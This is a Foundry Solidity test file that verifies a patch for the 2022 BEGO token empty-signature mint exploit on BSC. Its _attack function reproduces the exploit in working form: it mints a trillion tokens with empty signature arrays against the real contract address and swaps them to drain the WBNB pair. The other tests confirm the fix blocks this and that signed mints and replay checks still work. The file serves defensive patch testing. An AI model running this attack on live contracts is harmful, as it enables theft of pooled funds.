// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BEGO (BGeoToken) empty-signature mint (BSC, October 2022).
//
// The fix (patch/fix.diff): `isSigners()` ends with `return _signers.length > 0` instead of
// `return true`, so the `isSigned` modifier rejects an empty signer set. The patched runtime in
// patch/runtime/<address>.hex is patch/src/BGeoToken.sol compiled with the on-chain settings
// (solc 0.6.10, optimizer off; the original source reproduces the on-chain bytecode) by
// crypto-training's scripts/build-poc-patch.mjs: the same code the EVM Playground runs in
// "Patched" mode, etched over BGeoToken at the PoC's fork block.
//
// Run: _shared/run_poc.sh 2022-10-BEGO_exp -vv

interface IBGeo {
    function mint(uint256, string memory, address, bytes32[] memory, bytes32[] memory, uint8[] memory)
        external
        returns (bool);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function owner() external view returns (address);
    function addSigner(address) external;
    function isSigners(address[] memory) external view returns (bool);
    function txHashes(string memory) external view returns (bool);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract BEGOPatchTest is Test {
    IBGeo internal constant BEGO = IBGeo(0xc342774492b54ce5F8ac662113ED702Fc1b34972);
    IERC20Min internal constant WBNB = IERC20Min(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPancakeRouter internal constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    address internal constant PAIR = 0x88503F48e437a377f1aC2892cBB3a5b09949faDd;
    uint256 internal constant MINT_AMOUNT = 1_000_000_000_000 * 1e18; // as in test/BEGO_exp.sol
    string internal constant PATCHED_RUNTIME = "patch/runtime/0xc342774492b54ce5f8ac662113ed702fc1b34972.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_315_679); // same fork as test/BEGO_exp.sol
        vm.label(address(BEGO), "BEGO");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(ROUTER), "PS_ROUTER");
        vm.label(PAIR, "WBNB_BEGO_PAIR");
    }

    function _applyPatch() internal {
        vm.etch(address(BEGO), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _empty() internal pure returns (bytes32[] memory r, bytes32[] memory s, uint8[] memory v) {
        r = new bytes32[](0);
        s = new bytes32[](0);
        v = new uint8[](0);
    }

    /// The attack from test/BEGO_exp.sol: mint with empty signature arrays, then dump into the pair.
    function _attack() internal {
        (bytes32[] memory r, bytes32[] memory s, uint8[] memory v) = _empty();
        BEGO.mint(MINT_AMOUNT, "t", address(this), r, s, v);
        BEGO.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BEGO);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BEGO.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    // ---------------------------------------------------------------------------------------
    // Control: on the original BGeoToken the empty-array mint succeeds and drains the pair.
    function test_vulnerable_emptySignatureMintDrainsPair() public {
        uint256 pairBefore = WBNB.balanceOf(PAIR);
        _attack();
        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(PAIR), 18);
        assertEq(WBNB.balanceOf(address(this)), 12_037_249_252_714_479_992, "attacker takes ~12.04 WBNB");
        assertLt(WBNB.balanceOf(PAIR), 0.001 ether, "pair drained");
    }

    // ---------------------------------------------------------------------------------------
    // Patched: the same mint reverts with bad-signers; nothing is minted and the pair is intact.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = BEGO.totalSupply();
        uint256 pairBefore = WBNB.balanceOf(PAIR);
        assertFalse(BEGO.isSigners(new address[](0)), "empty signer set is not authorized");

        (bytes32[] memory r, bytes32[] memory s, uint8[] memory v) = _empty();
        vm.expectRevert(bytes("bad-signers"));
        BEGO.mint(MINT_AMOUNT, "t", address(this), r, s, v);

        emit log_named_decimal_uint("patched: attacker BEGO", BEGO.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: pair WBNB", WBNB.balanceOf(PAIR), 18);
        assertEq(BEGO.balanceOf(address(this)), 0, "no BEGO minted to the attacker");
        assertEq(BEGO.totalSupply(), supplyBefore, "total supply unchanged");
        assertFalse(BEGO.txHashes("t"), "txHash not consumed");
        assertEq(WBNB.balanceOf(PAIR), pairBefore, "pair keeps its WBNB");
        assertEq(WBNB.balanceOf(address(this)), 0, "attacker gets no WBNB");
    }

    // ---------------------------------------------------------------------------------------
    // Patched: a mint signed by a registered signer still works; a non-signer's signature and a
    // replayed txHash are still rejected.
    function test_patched_signedMintStillWorks() public {
        _applyPatch();
        (address signer, uint256 signerKey) = makeAddrAndKey("bridgeSigner");
        (, uint256 outsiderKey) = makeAddrAndKey("outsider");
        address user = makeAddr("bridgeUser");
        address receiver = makeAddr("receiver");
        uint256 amount = 500e18;
        string memory txHash = "0xbridge-deposit-1";

        vm.prank(BEGO.owner());
        BEGO.addSigner(signer);

        // The modifier signs keccak256(abi.encodePacked(uint8 bsc = 0, msg.sender, _txHash, _amount)).
        bytes32 digest = keccak256(abi.encodePacked(uint8(0), user, txHash, amount));
        bytes32[] memory r = new bytes32[](1);
        bytes32[] memory s = new bytes32[](1);
        uint8[] memory v = new uint8[](1);

        // A signature from an address that is not a registered signer is rejected.
        (v[0], r[0], s[0]) = vm.sign(outsiderKey, digest);
        vm.prank(user);
        vm.expectRevert(bytes("bad-signers"));
        BEGO.mint(amount, txHash, receiver, r, s, v);

        // The registered signer's signature authorizes the mint.
        (v[0], r[0], s[0]) = vm.sign(signerKey, digest);
        uint256 supplyBefore = BEGO.totalSupply();
        vm.prank(user);
        assertTrue(BEGO.mint(amount, txHash, receiver, r, s, v));
        assertEq(BEGO.balanceOf(receiver), amount, "receiver minted");
        assertEq(BEGO.totalSupply(), supplyBefore + amount, "supply grows by amount");
        assertTrue(BEGO.txHashes(txHash), "txHash recorded");

        // Replay of the same txHash is still blocked.
        vm.prank(user);
        vm.expectRevert(bytes("tx-hash-used"));
        BEGO.mint(amount, txHash, receiver, r, s, v);
    }
}
